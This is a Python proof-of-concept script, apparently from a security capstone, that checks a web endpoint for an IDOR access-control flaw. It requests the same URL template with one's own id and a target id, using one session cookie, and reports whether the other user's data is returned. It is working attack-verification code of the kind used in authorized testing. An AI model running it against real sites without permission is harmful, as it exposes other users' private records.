import argparse
import urllib.error
import urllib.parse
import urllib.request

def fetch(url: str, cookie: str, timeout: float) -> tuple[int, str]:
    headers = {'User-Agent': 'capstone-idor-poc/1.0'}
    if cookie:
        headers['Cookie'] = cookie
    req = urllib.request.Request(url, headers=headers, method='GET')
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', errors='replace')
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode('utf-8', errors='replace')

def main() -> int:
    parser = argparse.ArgumentParser(description='IDOR / Access Control PoC verifier')
    parser.add_argument('--url', required=True, help='URL template with {id}, e.g. https://lab.net/account?id={id}')
    parser.add_argument('--own-id', required=True)
    parser.add_argument('--target-id', required=True)
    parser.add_argument('--cookie', default='')
    parser.add_argument('--marker', default='')
    parser.add_argument('--timeout', type=float, default=10.0)
    args = parser.parse_args()

    own_status, own_body = fetch(args.url.format(id=urllib.parse.quote(args.own_id)), args.cookie, args.timeout)
    target_status, target_body = fetch(args.url.format(id=urllib.parse.quote(args.target_id)), args.cookie, args.timeout)

    leaked = target_status == 200 and (
        (args.marker and args.marker in target_body)
        or (not args.marker and len(target_body) > 0 and target_body != own_body)
    )
    print(f'OWN: status={own_status} len={len(own_body)}')
    print(f'TARGET: status={target_status} len={len(target_body)}')
    print('RESULT: VULNERABLE (IDOR confirmed)' if leaked else 'RESULT: NOT_CONFIRMED')
    return 0 if leaked else 1

if __name__ == '__main__':
    raise SystemExit(main())
